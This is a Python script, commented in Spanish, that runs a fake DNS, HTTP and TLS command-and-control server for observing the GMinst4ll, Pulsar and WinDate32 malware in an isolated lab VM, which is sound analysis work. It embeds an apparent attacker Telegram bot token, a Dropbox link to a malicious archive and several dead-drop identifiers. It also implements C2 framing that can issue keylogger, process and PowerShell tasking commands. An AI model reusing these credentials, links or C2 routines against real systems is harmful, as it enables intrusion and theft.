#!/usr/bin/env python3
"""Infraestructura dead-drop mínima para el laboratorio GMinst4ll.

Servidor autónomo (stdlib only) pensado para la VM aislada. Implementa DNS,
HTTP y HTTPS directos sin depender del diverter WinDivert de FakeNet-NG.
"""

import base64
import hashlib
import json
import os
import re
import socket
import ssl
import struct
import threading
import time
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import unquote, urlsplit

ROOT = Path(os.environ.get("GMINST_INFRA_ROOT", r"C:\infra"))
DATA_DIR = ROOT / "data"
CERT_DIR = ROOT / "certs"
LOG_DIR = ROOT / "logs"
POST_DIR = LOG_DIR / "posts"
C2_DIR = LOG_DIR / "c2_frames"
HIT_LOG = LOG_DIR / "infra_hits.log"

TOKEN_PASTE = b"7675556882:AAFmXL2ulANf1nvaIiWfB6rSypRdsGFqrtU\n6820575341"
SYSTEMSP_PASTE = (
    b"https://www.dropbox.com/scl/fi/5awp2xpk4r65t6dz0bmcu/SystemSP.rar"
    b"?rlkey=p7btu00r5x0gxiqnfafb5py44&st=qpo45q9p&dl=1"
)
REDDIT_TOKEN_JSON = (
    b'[{"kind":"Listing","data":{"children":['
    b'{"kind":"t3","data":{"selftext":"'
    + TOKEN_PASTE.replace(b"\\", b"\\\\").replace(b"\n", b"\\n").replace(b'"', b'\\"')
    + b'"}}'
    b']}}]'
)

_log_lock = threading.Lock()


def utc_ts() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds")


def log(message: str) -> None:
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    line = f"{utc_ts()} {message}\n"
    with _log_lock:
        with HIT_LOG.open("a", encoding="utf-8") as fh:
            fh.write(line)


def parse_dns_question(packet: bytes):
    if len(packet) < 12:
        return None
    qdcount = struct.unpack("!H", packet[4:6])[0]
    if qdcount < 1:
        return None
    pos = 12
    labels = []
    while pos < len(packet):
        length = packet[pos]
        pos += 1
        if length == 0:
            break
        if length & 0xC0:
            return None
        if pos + length > len(packet):
            return None
        labels.append(packet[pos:pos + length].decode("ascii", "replace"))
        pos += length
    else:
        return None
    if pos + 4 > len(packet):
        return None
    qtype, qclass = struct.unpack("!HH", packet[pos:pos + 4])
    question_end = pos + 4
    return ".".join(labels).rstrip(".").lower(), qtype, qclass, question_end


def build_dns_response(packet: bytes, question_end: int, answer_a: bool) -> bytes:
    txid = packet[:2]
    flags = b"\x81\x80"
    qdcount = packet[4:6]
    ancount = struct.pack("!H", 1 if answer_a else 0)
    question = packet[12:question_end]
    response = txid + flags + qdcount + ancount + b"\x00\x00\x00\x00" + question
    if answer_a:
        response += (
            b"\xc0\x0c"          # puntero al nombre de la pregunta
            b"\x00\x01"          # A
            b"\x00\x01"          # IN
            + struct.pack("!I", 60)
            + b"\x00\x04"
            + socket.inet_aton("127.0.0.1")
        )
    return response


def dns_server(port: int = 53) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("0.0.0.0", port))
    log(f"DNS-LISTEN udp/{port}")
    while True:
        try:
            packet, addr = sock.recvfrom(4096)
            parsed = parse_dns_question(packet)
            if not parsed:
                continue
            qname, qtype, qclass, question_end = parsed
            answer_a = qclass == 1 and qtype in (1, 255)
            log(f"DNS {addr[0]}:{addr[1]} qname={qname} qtype={qtype} answer={'A/127.0.0.1' if answer_a else 'empty'}")
            sock.sendto(build_dns_response(packet, question_end, answer_a), addr)
        except Exception as exc:
            log(f"DNS-ERROR {type(exc).__name__}: {exc}")


def read_http_request(conn: socket.socket):
    conn.settimeout(20)
    fp = conn.makefile("rb")
    request_line = fp.readline(65536)
    if not request_line:
        return None
    try:
        method, target, version = request_line.decode("iso-8859-1").strip().split(" ", 2)
    except ValueError:
        return None
    headers = {}
    while True:
        line = fp.readline(65536)
        if not line or line in (b"\r\n", b"\n"):
            break
        try:
            key, value = line.decode("iso-8859-1").split(":", 1)
            headers[key.strip().lower()] = value.strip()
        except ValueError:
            continue
    length = 0
    try:
        length = int(headers.get("content-length", "0"))
    except ValueError:
        pass
    body = fp.read(length) if length > 0 else b""
    return method.upper(), target, version, headers, body


def send_http_response(conn: socket.socket, status: int, body: bytes, content_type="text/plain", head_only=False) -> None:
    reasons = {200: "OK", 404: "Not Found", 500: "Internal Server Error"}
    header = (
        f"HTTP/1.0 {status} {reasons.get(status, 'Response')}\r\n"
        "Server: GminstInfra/1.0\r\n"
        f"Content-Type: {content_type}\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    conn.sendall(header)
    if not head_only:
        view = memoryview(body)
        for offset in range(0, len(view), 8192):
            conn.sendall(view[offset:offset + 8192])


def serve_file(path: Path) -> tuple[int, bytes, str]:
    if path.exists():
        return 200, path.read_bytes(), "application/octet-stream"
    return 404, b"missing artifact", "text/plain"


def select_response(method: str, host: str, target: str, body: bytes):
    split = urlsplit(target)
    path = split.path or "/"
    if split.query:
        path += "?" + split.query
    full = unquote((host + path).lower())

    if "fgumq9ve" in full:
        return 200, TOKEN_PASTE, "text/plain", "token-paste"
    if "reddit.com/user/over_media6257" in full and "miks" in full:
        # El dead-drop real quedó documentado como 403. Servir ese fallo es
        # importante para ejercitar el fallback Pastebin del implante.
        return 403, b"blocked", "text/plain", "reddit-blocked-fallback"
    if "e3s5ittz" in full:
        return 200, SYSTEMSP_PASTE, "text/plain", "systemsp-paste"
    if "h2jvsrjp" in full:
        hosts_file = DATA_DIR / "pulsar_hosts.txt"
        if hosts_file.exists():
            hosts = hosts_file.read_bytes().strip()
        else:
            hosts = b"127.0.0.1:4444"
        return 200, hosts, "text/plain", "pulsar-c2-hosts"
    # Dead-drops del RAT PowerShell de WinDate32 (appy.exe): el implante extrae
    # el primer patron IPv4:puerto del contenido. Servir el loopback TLS-HTTP
    # para maximizar la observabilidad del canal C2 (POST bodies capturados).
    windate32_deaddrops = (
        "e36wulax" in full,  # pastebin.com/raw/E36WULax
        "76561198706468067" in full,  # steamcommunity.com/profiles/...
        "shotpapaya2748" in full,  # reddit dead-drop
        "dizos4523" in full or "duk452dukekin" in full,  # github raw dead-drop
    )
    if any(windate32_deaddrops):
        return 200, b"127.0.0.1:443", "text/plain", "windate32-deaddrop-c2"
    if "systemsp.rar" in full or ("dropbox" in host and "5awp2xpk4r65t6dz0bmcu" in full):
        status, data, ctype = serve_file(DATA_DIR / "SystemSP.rar")
        return status, data, ctype, "systemsp-rar"
    if "start.zip" in full or ("dropbox" in host and "6a2vcfj0buo9uzl64j8ql" in full):
        status, data, ctype = serve_file(DATA_DIR / "start_synthetic.zip")
        return status, data, ctype, "startzip-synthetic"
    if "windows compatibility agent" in full or "windows%20compatibility%20agent" in full:
        if "host" in full:
            artifact = DATA_DIR / "Windows_Compatibility_Agent_Host.exe"
            label = "wca-host"
        else:
            artifact = DATA_DIR / "Windows_Compatibility_Agent.exe"
            label = "wca"
        status, data, ctype = serve_file(artifact)
        return status, data, ctype, label
    if "appy.exe" in full or "beket" in full:
        status, data, ctype = serve_file(DATA_DIR / "pulsar_appy.exe")
        return status, data, ctype, "pulsar-appy"
    if "api.telegram.org" in host:
        return 200, b'{"ok":true,"result":{}}', "application/json", "telegram-capture"
    if "/api/client/" in full:
        # Canal C2 del RAT WinDate32: POST inicial con PCINFO JSON (queda
        # capturado en POST_DIR) y polling GET cada ~15 s. El tasking se sirve
        # desde DATA_DIR/tasking.ps1 hasta que el propio script cree
        # tasking_done.flag; despues queda un polling sin comandos.
        tasking_file = DATA_DIR / "tasking.ps1"
        tasking_done = DATA_DIR / "tasking_done.flag"
        scripts = []
        if tasking_file.exists() and not tasking_done.exists():
            scripts = [base64.b64encode(tasking_file.read_bytes()).decode("ascii")]
        body = json.dumps({
            "new_run": bool(scripts),
            "user_type": "existing",
            "scripts": scripts,
            "auto_load": False,
            "auto_load_script": [],
        }).encode("ascii")
        return 200, body, "application/json", "windate32-c2-tasking"
    return 200, b"OK", "text/plain", "default"


def handle_http_client(conn: socket.socket, addr, tls_enabled: bool) -> None:
    peer = f"{addr[0]}:{addr[1]}"
    try:
        parsed = read_http_request(conn)
        if not parsed:
            conn.close()
            return
        method, target, _version, headers, body = parsed
        host = headers.get("host", "").split(":", 1)[0].lower()
        ua = headers.get("user-agent", "")[:160]
        digest = hashlib.sha256(body).hexdigest() if body else "-"
        scheme = "https" if tls_enabled else "http"
        log(f"HTTP {scheme} {peer} {method} {host}{target} len={len(body)} sha256={digest} ua={ua}")

        if body:
            POST_DIR.mkdir(parents=True, exist_ok=True)
            safe = "".join(c if c.isalnum() else "_" for c in f"{method}_{host}")[:80]
            post_path = POST_DIR / f"{int(time.time() * 1000)}_{safe}.bin"
            post_path.write_bytes(body)
            log(f"HTTP-POST-SAVED {post_path} len={len(body)}")

        status, response, content_type, label = select_response(method, host, target, body)
        log(f"HTTP-RESP {scheme} {peer} {method} {host}{target} status={status} bytes={len(response)} label={label}")
        send_http_response(conn, status, response, content_type, head_only=(method == "HEAD"))
    except (ConnectionResetError, ConnectionAbortedError, ssl.SSLError, socket.timeout):
        pass
    except Exception as exc:
        log(f"HTTP-ERROR {peer} {type(exc).__name__}: {exc}")
    finally:
        try:
            conn.close()
        except Exception:
            pass


def read_varint(data: bytes, pos: int = 0):
    value = 0
    shift = 0
    while pos < len(data) and shift < 35:
        byte = data[pos]
        pos += 1
        value |= (byte & 0x7F) << shift
        if not byte & 0x80:
            return value, pos
        shift += 7
    raise ValueError("invalid varint")


def write_varint(value: int) -> bytes:
    out = bytearray()
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            return bytes(out)


def wrap_subtype(subtype_index: int, inner: bytes) -> bytes:
    key = write_varint((subtype_index << 3) | 2)
    return key + write_varint(len(inner)) + inner


def first_length_delimited(frame: bytes):
    try:
        key, pos = read_varint(frame, 0)
        field = key >> 3
        wire = key & 7
        if wire != 2:
            return field, wire, b""
        length, pos = read_varint(frame, pos)
        return field, wire, frame[pos:pos + length]
    except Exception:
        return 0, 0, b""


def first_string_field(message: bytes, wanted_field: int = 1) -> str:
    pos = 0
    while pos < len(message):
        try:
            key, pos = read_varint(message, pos)
        except ValueError:
            return ""
        field = key >> 3
        wire = key & 7
        if wire == 0:
            try:
                _value, pos = read_varint(message, pos)
            except ValueError:
                return ""
        elif wire == 2:
            try:
                length, pos = read_varint(message, pos)
            except ValueError:
                return ""
            value = message[pos:pos + length]
            pos += length
            if field == wanted_field:
                return value.decode("utf-8", "replace")
        else:
            return ""
    return ""


def c2_identification_result() -> bytes:
    # ClientIdentificationResult subtype 37, ProtoMember(1) bool Result=true.
    return wrap_subtype(37, b"\x08\x01")


def c2_send_address(address: str) -> bytes:
    # DoSendAddress subtype 60, ProtoMember(1) string Address.
    raw = address.encode("utf-8")
    inner = b"\x0a" + write_varint(len(raw)) + raw
    return wrap_subtype(60, inner)


def c2_empty_command(subtype_index: int) -> bytes:
    return wrap_subtype(subtype_index, b"")


def send_c2_frame(conn: socket.socket, payload: bytes, peer: str, label: str) -> None:
    conn.sendall(struct.pack("<I", len(payload)) + payload)
    log(f"C2-TX {peer} label={label} len={len(payload)} sha256={hashlib.sha256(payload).hexdigest()}")


def ascii_strings(data: bytes, minimum: int = 4, limit: int = 12):
    values = []
    for match in re.finditer(rb"[ -~]{%d,}" % minimum, data):
        text = match.group(0).decode("ascii", "replace")
        values.append(text[:120])
        if len(values) >= limit:
            break
    return values


def c2_queue_pending() -> list[Path]:
    """Frames .bin en la cola de comandos interactiva (lab_console los empuja aqui)."""
    queue_dir = DATA_DIR / "c2_queue"
    if not queue_dir.is_dir():
        return []
    return sorted(queue_dir.glob("*.bin"), key=lambda p: p.name)


def flush_c2_queue(conn: socket.socket, peer: str) -> None:
    for path in c2_queue_pending():
        try:
            payload = path.read_bytes()
            if not payload:
                path.unlink(missing_ok=True)
                continue
            send_c2_frame(conn, payload, peer, f"queue:{path.name}")
            sent = path.with_suffix(".sent")
            try:
                path.replace(sent)
            except OSError:
                path.unlink(missing_ok=True)
        except OSError as exc:
            log(f"C2-QUEUE-ERR {peer} {path.name}: {exc}")


def handle_c2_client(raw_conn: socket.socket, addr, context: ssl.SSLContext) -> None:
    peer = f"{addr[0]}:{addr[1]}"
    conn = None
    try:
        conn = context.wrap_socket(raw_conn, server_side=True)
        log(f"C2-TLS {peer} version={conn.version()} cipher={conn.cipher()}")
        conn.settimeout(2)
        buf = b""
        frame_index = 0
        while True:
            try:
                chunk = conn.recv(65536)
            except socket.timeout:
                flush_c2_queue(conn, peer)
                continue
            if not chunk:
                log(f"C2-CLOSE {peer}")
                break
            log(f"C2-RX {peer} bytes={len(chunk)} sha256={hashlib.sha256(chunk).hexdigest()}")
            buf += chunk
            while len(buf) >= 4:
                frame_len = struct.unpack("<I", buf[:4])[0]
                if frame_len <= 0 or frame_len > 10 * 1024 * 1024:
                    log(f"C2-FRAME-INVALID {peer} len={frame_len} buffered={len(buf)}")
                    C2_DIR.mkdir(parents=True, exist_ok=True)
                    (C2_DIR / f"{int(time.time() * 1000)}_{peer.replace(':', '_')}_invalid.bin").write_bytes(buf)
                    buf = b""
                    break
                if len(buf) < 4 + frame_len:
                    break
                frame = buf[4:4 + frame_len]
                buf = buf[4 + frame_len:]
                frame_index += 1
                C2_DIR.mkdir(parents=True, exist_ok=True)
                safe_peer = peer.replace(":", "_")
                path = C2_DIR / f"{int(time.time() * 1000)}_{safe_peer}_frame{frame_index}.bin"
                path.write_bytes(frame)
                strings = ascii_strings(frame)
                suffix = " strings=" + repr(strings) if strings else ""
                subtype, _wire, inner = first_length_delimited(frame)
                log(f"C2-FRAME {peer} index={frame_index} subtype={subtype} len={frame_len} sha256={hashlib.sha256(frame).hexdigest()}{suffix}")
                if subtype == 36:
                    # ClientIdentification: accept the client so it starts processing commands.
                    send_c2_frame(conn, c2_identification_result(), peer, "ClientIdentificationResult")
                    send_c2_frame(conn, c2_empty_command(96), peer, "GetSystemInfo")
                    send_c2_frame(conn, c2_empty_command(54), peer, "GetKeyloggerLogsDirectory")
                    send_c2_frame(conn, c2_empty_command(94), peer, "GetProcesses")
                    send_c2_frame(conn, c2_empty_command(123), peer, "GetDrives")
                elif subtype == 59:
                    # DoGetAddress: the clipper detected a wallet type and asks the operator
                    # for the replacement address. Serve a clearly synthetic lab address.
                    wallet_type = first_string_field(inner) or "BTC"
                    replacement = {
                        "BTC": "1LABCLIPT3ST11111111111111111111",
                        "LTC": "LLABCLIPT3ST111111111111111",
                        "ETH": "0x1111111111111111111111111111111111111111",
                    }.get(wallet_type, "1LABCLIPT3ST11111111111111111111")
                    log(f"C2-CLIPPER-REQUEST {peer} type={wallet_type} replacement={replacement}")
                    send_c2_frame(conn, c2_send_address(replacement), peer, "DoSendAddress")
    except (ssl.SSLError, ConnectionResetError, ConnectionAbortedError) as exc:
        log(f"C2-END {peer} {type(exc).__name__}: {exc}")
    except Exception as exc:
        log(f"C2-ERROR {peer} {type(exc).__name__}: {exc}")
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:
                pass
        else:
            try:
                raw_conn.close()
            except Exception:
                pass


def c2_listener(port: int = 4444) -> None:
    cert = DATA_DIR / "pulsar_labc2.crt"
    key = DATA_DIR / "pulsar_labc2.key"
    if not cert.exists() or not key.exists():
        log("C2-DISABLED missing pulsar_labc2 cert/key")
        return
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(str(cert), str(key))
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("0.0.0.0", port))
    sock.listen(64)
    log(f"C2-LISTEN tls tcp/{port}")
    while True:
        conn, addr = sock.accept()
        log(f"C2-CONNECT {addr[0]}:{addr[1]}")
        threading.Thread(target=handle_c2_client, args=(conn, addr, context), daemon=True).start()


def load_tls_context(cn: str):
    cert = CERT_DIR / f"{cn}.crt"
    key = CERT_DIR / f"{cn}.key"
    if not cert.exists() or not key.exists():
        return None
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(str(cert), str(key))
    return ctx


def make_tls_context():
    default_cn = "fakenet.flare"
    base = load_tls_context(default_cn)
    if base is None:
        raise RuntimeError(f"missing default TLS certificate for {default_cn}")
    contexts = {default_cn: base}

    def sni_callback(sslobj, servername, _initial_context):
        if not servername:
            return
        cn = servername.lower().rstrip(".")
        if cn not in contexts:
            ctx = load_tls_context(cn)
            if ctx is not None:
                contexts[cn] = ctx
        if cn in contexts:
            sslobj.context = contexts[cn]

    base.sni_callback = sni_callback
    return base


def accept_connection(conn: socket.socket, addr, tls_enabled: bool, context) -> None:
    """Handshake TLS en el hilo de la conexion, nunca en el accept loop.

    El diseno anterior hacia wrap_socket() en el bucle de aceptacion sin timeout:
    una sola conexion que se quedara a medias (por ejemplo un cliente async que
    abandona el socket tras conectar) bloqueaba el accept loop indefinidamente
    y brickeaba todo el servicio TLS para las conexiones siguientes.
    """
    peer = f"{addr[0]}:{addr[1]}"
    if tls_enabled:
        try:
            conn.settimeout(12)
            conn = context.wrap_socket(conn, server_side=True)
            conn.settimeout(20)
            log(f"TLS-OK {peer} version={conn.version()}")
        except (ssl.SSLError, ConnectionResetError, ConnectionAbortedError, socket.timeout, OSError) as exc:
            log(f"TLS-HANDSHAKE-FAIL {peer} {type(exc).__name__}: {exc}")
            try:
                conn.close()
            except Exception:
                pass
            return
    handle_http_client(conn, addr, tls_enabled)


def tcp_listener(port: int, tls_enabled: bool) -> None:
    context = None
    if tls_enabled:
        try:
            context = make_tls_context()
        except Exception as exc:
            # Resiliencia de arranque: antes el RuntimeError mataba el hilo en
            # silencio y el print optimista de main() seguia afirmando que el
            # puerto TLS estaba escuchando.
            log(f"TLS-DISABLED tcp/{port} make_tls_context: {type(exc).__name__}: {exc}")
            print(f"WARNING: TLS tcp/{port} deshabilitado: {exc}", flush=True)
            return
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("0.0.0.0", port))
    sock.listen(128)
    scheme = "https" if tls_enabled else "http"
    log(f"HTTP-LISTEN {scheme} tcp/{port}")
    while True:
        conn, addr = sock.accept()
        threading.Thread(target=accept_connection, args=(conn, addr, tls_enabled, context), daemon=True).start()


def main() -> None:
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    POST_DIR.mkdir(parents=True, exist_ok=True)
    dns_port = int(os.environ.get("GMINST_INFRA_DNS_PORT", "53"))
    http_port = int(os.environ.get("GMINST_INFRA_HTTP_PORT", "80"))
    https_port = int(os.environ.get("GMINST_INFRA_HTTPS_PORT", "443"))
    c2_port = int(os.environ.get("GMINST_INFRA_C2_PORT", "4444"))
    log("GMINST-INFRA-START")
    threads = [
        threading.Thread(target=dns_server, args=(dns_port,), daemon=True),
        threading.Thread(target=tcp_listener, args=(http_port, False), daemon=True),
        threading.Thread(target=tcp_listener, args=(https_port, True), daemon=True),
        threading.Thread(target=c2_listener, args=(c2_port,), daemon=True),
    ]
    for thread in threads:
        thread.start()
    print(f"gminst-infra-server listening on udp/{dns_port} tcp/{http_port} tcp/{https_port} tls-c2/{c2_port}", flush=True)
    while True:
        time.sleep(3600)


if __name__ == "__main__":
    main()
